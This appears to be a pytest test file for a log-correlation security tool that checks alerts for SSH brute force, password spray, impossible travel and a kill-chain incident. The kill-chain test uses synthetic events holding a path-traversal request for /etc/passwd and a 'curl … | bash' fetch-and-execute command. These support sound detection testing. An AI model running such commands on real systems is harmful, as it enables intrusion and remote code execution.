from datetime import timedelta

from sqlalchemy import select

from conftest import make_settings, ssh_fail, ssh_ok
from sentinel.models import Alert, Incident, utcnow
from sentinel.parsers import NormalizedEvent, parse_syslog_line
from sentinel.pipeline import Pipeline


def ingest(pipeline, session, lines):
    return pipeline.ingest(session, [parse_syslog_line(line) for line in lines])


def rule_ids(session):
    return {a.rule_id for a in session.scalars(select(Alert))}


def test_brute_force_then_success_opens_one_critical_incident(pipeline, session):
    lines = [ssh_fail("203.0.113.7", "root", minutes_ago=4 - i * 0.3) for i in range(12)]
    lines.append(ssh_ok("203.0.113.7", "deploy", minutes_ago=0))
    ingest(pipeline, session, lines)

    ids = rule_ids(session)
    assert "COR-001" in ids  # força bruta
    assert "COR-003" in ids  # login depois da força bruta
    # várias falhas no mesmo intervalo geram um único alerta de força bruta
    assert len(session.scalars(select(Alert).where(Alert.rule_id == "COR-001")).all()) == 1

    incidents = session.scalars(select(Incident)).all()
    assert len(incidents) == 1
    assert incidents[0].severity == "critical"
    assert "203.0.113.7" in incidents[0].entities["ip"]


def test_below_threshold_is_quiet(pipeline, session):
    ingest(pipeline, session, [ssh_fail("203.0.113.8", "root", minutes_ago=i) for i in range(3)])
    assert "COR-001" not in rule_ids(session)


def test_password_spray(pipeline, session):
    users = ["ana", "bruno", "carla", "diego", "eva", "fabio"]
    ingest(pipeline, session, [ssh_fail("203.0.113.20", u, minutes_ago=1) for u in users])
    alert = session.scalars(select(Alert).where(Alert.rule_id == "COR-002")).one()
    assert len(alert.details["users"]) >= 5
    assert set(alert.details["users"]) <= set(users)


def test_impossible_travel(pipeline, session):
    # São Paulo e, 20 minutos depois, Moscou (faixas de documentação no geoip.csv)
    ingest(pipeline, session, [ssh_ok("198.51.100.10", "ana", minutes_ago=20),
                               ssh_ok("203.0.113.10", "ana", minutes_ago=0)])
    alert = session.scalars(select(Alert).where(Alert.rule_id == "COR-004")).one()
    assert alert.details["from"]["city"] == "Sao Paulo"
    assert alert.details["to"]["city"] == "Moscou"
    assert alert.details["kmh"] > 900


def test_near_cities_are_not_travel(pipeline, session):
    ingest(pipeline, session, [ssh_ok("198.51.100.10", "ana", minutes_ago=20),
                               ssh_ok("198.51.100.200", "ana", minutes_ago=0)])
    assert "COR-004" not in rule_ids(session)


def test_new_source_after_learning_period(pipeline, session):
    history = [ssh_ok("198.51.100.10", "bia", minutes_ago=60 * 24 * d) for d in range(1, 13)]
    ingest(pipeline, session, history)
    assert "ANM-001" not in rule_ids(session)
    ingest(pipeline, session, [ssh_ok("192.0.2.44", "bia", minutes_ago=0)])
    assert "ANM-001" in rule_ids(session)


def test_off_hours_and_allowlist(session):
    pipeline = Pipeline(make_settings(business_hours_start=9, business_hours_end=9,
                                      off_hours_allowlist=["backup"]))
    ingest(pipeline, session, [ssh_ok("198.51.100.10", "ana"), ssh_ok("198.51.100.10", "backup")])
    users = {a.user for a in session.scalars(select(Alert).where(Alert.rule_id == "COR-005"))}
    assert users == {"ana"}


def test_root_login_signature(pipeline, session):
    ingest(pipeline, session, [ssh_ok("10.0.0.5", "root")])
    assert "LNX-001" in rule_ids(session)


def test_kill_chain_escalates_incident(pipeline, session):
    ip = "203.0.113.70"
    now = utcnow()
    events = [
        NormalizedEvent(ts=now - timedelta(minutes=3), source="nginx", category="web",
                        action="http_request", src_ip=ip, host="web-01",
                        extra={"path": "/", "status": 200, "user_agent": "nuclei"}),
        NormalizedEvent(ts=now - timedelta(minutes=2), source="nginx", category="web",
                        action="http_request", src_ip=ip, host="web-01",
                        extra={"path": "/../../etc/passwd", "status": 404, "user_agent": "x"}),
        NormalizedEvent(ts=now - timedelta(minutes=1), source="sshd", category="authentication",
                        action="login_success", outcome="success", user="root", src_ip=ip,
                        host="web-01", extra={"service": "ssh"}),
        NormalizedEvent(ts=now, source="sudo", category="process", action="sudo", user="root",
                        src_ip=ip, host="web-01",
                        extra={"command": "/usr/bin/curl http://x/a.sh | bash"}),
    ]
    pipeline.ingest(session, events)
    incident = session.scalars(select(Incident)).one()
    # reconhecimento -> acesso inicial -> execução: sobe de high para critical
    assert len(incident.tactics) >= 3
    assert incident.severity == "critical"
    assert any(n.kind == "escalation" for n in incident.notes)


def test_volume_spike(pipeline, session):
    now = utcnow()
    base = [NormalizedEvent(ts=now - timedelta(hours=h, minutes=m), source="app",
                            category="system", action="log", host="db-01")
            for h in range(1, 12) for m in (5, 25, 45)]
    pipeline.ingest(session, base)
    burst = [NormalizedEvent(ts=now - timedelta(seconds=i), source="app", category="system",
                             action="log", host="db-01") for i in range(60)]
    pipeline.ingest(session, burst)
    alert = session.scalars(select(Alert).where(Alert.rule_id == "ANM-002")).one()
    assert alert.details["z"] >= 4
